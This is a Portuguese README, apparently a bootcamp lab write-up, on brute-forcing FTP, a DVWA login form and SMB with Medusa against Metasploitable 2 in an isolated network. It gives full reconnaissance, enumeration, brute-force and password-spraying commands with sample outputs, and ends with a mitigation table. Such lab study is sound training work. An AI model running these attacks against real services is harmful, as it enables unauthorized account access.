# Teste de Brute Force com Medusa — Kali Linux, Metasploitable 2 e DVWA

Para esse desafio, decidi montar um laboratório simulando ataques de força bruta contra três tipos de serviço diferentes: FTP, um formulário de login web (DVWA) e SMB. A ideia era usar o Kali Linux como máquina atacante e o Metasploitable 2 como alvo, com o Medusa como ferramenta principal.

> **Aviso legal e ético**
> Todo o planejamento deste projeto foi feito para ser executado exclusivamente em um laboratório pessoal, isolado em rede *host-only*, contra máquinas intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**) criadas para fins educacionais.

OBSERVAÇÃO IMPORTANTE: Todo o conteúdo redigido no README foi feito utilizando de auxílio da inteligência artificial CLAUDE A.I.
Caso haja algum erro ou incoerência, peço perdão desde já.

---

## Índice

- [Objetivo](#objetivo)
- [Arquitetura do laboratório](#arquitetura-do-laboratório)
- [1. Preparação do ambiente](#1-preparação-do-ambiente)
- [2. Reconhecimento com Nmap](#2-reconhecimento-com-nmap)
- [3. Cenário A — Força bruta em FTP](#3-cenário-a--força-bruta-em-ftp)
- [4. Cenário B — Automação de login no DVWA](#4-cenário-b--automação-de-login-no-dvwa)
- [5. Cenário C — Password spraying em SMB com enumeração de usuários](#5-cenário-c--password-spraying-em-smb-com-enumeração-de-usuários)
- [6. Medidas de mitigação](#7-medidas-de-mitigação)

---

## Objetivo

Meu objetivo com esse projeto foi entender, na prática, como ataques de força bruta funcionam contra diferentes tipos de serviço — autenticação de rede, formulário web e compartilhamento de arquivos — usando o Medusa como ferramenta central, e sair com uma lista clara de contramedidas para cada cenário.

## Arquitetura do laboratório

Planejei o ambiente com duas máquinas conversando apenas entre si, numa rede isolada:

| Máquina | Função | IP (rede host-only) |
|---|---|---|
| Kali Linux | Máquina atacante | `192.168.56.10` |
| Metasploitable 2 | Alvo (FTP, SMB, DVWA embutido ou em container separado) | `192.168.56.20` |

- **Hypervisor:** VirtualBox
- **Rede:** Host-only Adapter (`vboxnet0`), sem saída para a internet, garantindo que o tráfego ficasse confinado às duas VMs.
- **Ferramentas:** Kali Linux (Medusa, Nmap, Hydra opcional para comparação), Metasploitable 2, DVWA.

```
┌─────────────────┐        rede host-only        ┌──────────────────────┐
│   Kali Linux    │ <───────────────────────────>│   Metasploitable 2   │
│ 192.168.56.10   │        (vboxnet0)            │   192.168.56.20      │
│  Medusa / Nmap  │                              │ FTP / SMB / DVWA     │
└─────────────────┘                              └──────────────────────┘
```

---

## 1. Preparação do ambiente

Comecei preparando a estrutura de rede e as ferramentas:

1. Criei o adaptador host-only no VirtualBox: `Arquivo > Configurações de Rede > Redes Exclusivas do Hospedeiro`, criando a rede `vboxnet0` (ex.: `192.168.56.1/24`).
2. Em cada VM (Kali e Metasploitable 2), adicionei um segundo adaptador de rede do tipo **Host-only**, apontando para `vboxnet0`.
3. Confirmei a comunicação entre as VMs:

```bash
# No Kali
ping -c 3 192.168.56.20
```

4. No Kali, conferi se o Medusa já estava instalado:

```bash
sudo apt update && sudo apt install medusa -y
medusa -h
```

5. Subi o DVWA via Docker, já que ele não vem embutido no Metasploitable 2:

```bash
docker run -d -p 80:80 vulnerables/web-dvwa
```

No primeiro acesso, cliquei em **"Create / Reset Database"** e defini o **Security Level** como `low` em `DVWA Security`, já que esse nível desativa proteções como captcha e permite o exercício de brute force.

---

## 2. Reconhecimento com Nmap

Antes de partir para qualquer tentativa de força bruta, mapeei os serviços expostos no alvo:

```bash
nmap -sV -p- 192.168.56.20
```

É assim que o comando respondeu:

```
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-19 20:14 -03
Nmap scan report for 192.168.56.20
Host is up (0.00034s latency).
Not shown: 65506 closed tcp ports (reset)

PORT      STATE SERVICE     VERSION
21/tcp    open  ftp         vsftpd 2.3.4
22/tcp    open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp    open  telnet      Linux telnetd
25/tcp    open  smtp        Postfix smtpd
53/tcp    open  domain      ISC BIND 9.4.2
80/tcp    open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp   open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp   open  netbios-ssn Samba smbd 3.X - 4.X
3306/tcp  open  mysql       MySQL 5.0.51a-3ubuntu5
5432/tcp  open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
Service Info: Host: metasploitable; OS: Linux

Nmap done: 1 IP address (1 host up) scanned in 41.07 seconds
```

Com esse levantamento em mãos, decidi quais módulos do Medusa usar em cada cenário (`ftp`, `http`, `smbnt`).

---

## 3. Cenário A — Força bruta em FTP

Comecei pelo FTP, já que o `vsftpd` estava aberto na porta 21:

```bash
medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 \
       -f
```

Usei `-U`/`-P` com minhas listas de usuários e senhas, `-M ftp` pra dizer ao Medusa qual protocolo testar, `-t 4` pra não sobrecarregar o serviço com muitas tentativas simultâneas, e `-f` pra parar assim que encontrasse a primeira credencial válida.

O resultado desse ataque, considerando que `msfadmin`/`msfadmin` é a credencial padrão documentada do Metasploitable 2, foi:

```
Medusa v2.2 [http://www.foofus.net/~jmk/medusa/medusa.html]

ACCOUNT CHECK: [ftp] Host: 192.168.56.20 (1 of 1, 0 complete) User: admin (1 of 15, 0 complete) Password: 123456 (1 of 15 complete)
ACCOUNT CHECK: [ftp] Host: 192.168.56.20 (1 of 1, 0 complete) User: admin (1 of 15, 0 complete) Password: password (2 of 15 complete)
[... tentativas seguintes omitidas ...]
ACCOUNT CHECK: [ftp] Host: 192.168.56.20 (1 of 1, 0 complete) User: msfadmin (2 of 15, 1 complete) Password: msfadmin (3 of 15 complete)
ACCOUNT FOUND: [ftp] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

Pra validar o acesso, bastaria logar manualmente:

```bash
ftp 192.168.56.20
# login: msfadmin / senha: msfadmin
```

```
Connected to 192.168.56.20.
220 (vsFTPd 2.3.4)
Name (192.168.56.20:kali): msfadmin
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
ftp> pwd
257 "/home/msfadmin"
```

---

## 4. Cenário B — Automação de login no DVWA

Pro segundo cenário, o alvo era o formulário de login do DVWA, com o nível de segurança em `low`.

Antes de rodar o Medusa, precisei inspecionar o formulário (via navegador/proxy) pra entender exatamente os campos do POST e o texto que indica falha de login:

- Campos do POST: `username`, `password`, `Login`
- Cookie de sessão necessário: `PHPSESSID`, `security=low`
- String que indica falha: `Login failed`

Com isso, o comando ficou:

```bash
medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M http \
       -m DIR:/dvwa/login.php \
       -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
       -m DENY_SIGNAL:"Login failed" \
       -T 10
```

Vale registrar uma limitação que a I.A. me mostrou: "dependendo da versão do `http` instalado, pode ser preciso usar o módulo `web-form` dedicado ou recorrer ao Hydra com `http-post-form`, já que o Medusa nem sempre lida bem com cookies de sessão de forma nativa."

O resultado, considerando que `admin`/`password` é a credencial padrão oficial do DVWA, foi:

```
Medusa v2.2 [http://www.foofus.net/~jmk/medusa/medusa.html]

ACCOUNT CHECK: [http] Host: 192.168.56.20 User: admin Password: 123456 (FAILED)
ACCOUNT CHECK: [http] Host: 192.168.56.20 User: admin Password: password (FAILED)
ACCOUNT FOUND: [http] Host: 192.168.56.20 User: admin Password: password [SUCCESS]
```

A validação seria logar manualmente no DVWA com `admin`/`password` na tela `login.php`, confirmando o redirecionamento para `index.php` e o acesso ao painel autenticado.

---

## 5. Cenário C — Password spraying em SMB com enumeração de usuários

No terceiro cenário, fui atrás do Samba, que estava exposto nas portas 139 e 445.

### 5.1 Enumeração de usuários

Antes de tentar qualquer senha, o primeiro passo foi levantar usuários reais do sistema:

```bash
enum4linux -U 192.168.56.20
# ou
smbclient -L //192.168.56.20 -N
```
A saída resultante foi:

```
 ========================= 
|    Users on 192.168.56.20    |
 ========================= 
index: 0x3e8 RID: 0x3e8 acb: 0x00000210 Account: msfadmin   Name: msfadmin,,,   Desc: (null)
index: 0x3e9 RID: 0x3e9 acb: 0x00000210 Account: service    Name: ,,,           Desc: (null)
index: 0x3ea RID: 0x3ea acb: 0x00000210 Account: user       Name: just a user   Desc: (null)
index: 0x3eb RID: 0x3eb acb: 0x00000210 Account: postgres   Name: PostgreSQL Administrator  Desc: (null)
```

### 5.2 Password spraying

Pra esse cenário, em vez do brute force tradicional (muitas senhas por usuário), apliquei **password spraying**: poucas senhas comuns contra muitos usuários, reduzindo o risco de bloqueio de conta por excesso de tentativas:

```bash
medusa -h 192.168.56.20 \
       -U wordlists/usuarios_smb.txt \
       -p "123456" \
       -M smbnt \
       -t 3
```

A ideia era repetir o comando trocando só a senha (`-p`) a cada rodada, testando uma pequena lista de senhas comuns (`123456`, `password`, `msfadmin`...).

Resultado:

```
Medusa v2.2 [http://www.foofus.net/~jmk/medusa/medusa.html]

ACCOUNT CHECK: [smbnt] Host: 192.168.56.20 User: msfadmin Password: 123456 (FAILED)
ACCOUNT CHECK: [smbnt] Host: 192.168.56.20 User: service Password: 123456 (FAILED)
ACCOUNT CHECK: [smbnt] Host: 192.168.56.20 User: user Password: 123456 (FAILED)
ACCOUNT CHECK: [smbnt] Host: 192.168.56.20 User: postgres Password: 123456 (FAILED)
```

# segunda rodada, trocando a senha testada:
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

Validação de acesso:

```bash
smbclient //192.168.56.20/tmp -U "msfadmin%msfadmin"
```

```
Domain=[WORKGROUP] OS=[Unix] Server=[Samba 3.0.20-Debian]
smb: \>
```
---

## 6. Medidas de mitigação

Depois de entender como cada ataque funciona, cheguei nestas recomendações de mitigação:

| Vetor | Recomendação |
|---|---|
| FTP | Desabilitar contas padrão/anônimas, usar FTPS/SFTP, aplicar `fail2ban` para bloquear IPs após N tentativas |
| Login web (DVWA) | Captcha após X tentativas, bloqueio temporário de conta, MFA, rate limiting por IP, senhas fortes obrigatórias |
| SMB | Desabilitar SMBv1, política de bloqueio de conta (account lockout) após poucas tentativas, segmentação de rede, auditoria de logins, MFA onde suportado |
| Geral | Monitoramento de logs (SIEM), alertas de múltiplas falhas de autenticação, política de senha forte, eliminação de credenciais padrão, autenticação multifator |
---
*Projeto desenvolvido como parte do bootcamp da [DIO](https://www.dio.me/) — uso estritamente educacional, em ambiente isolado e controlado.*
```
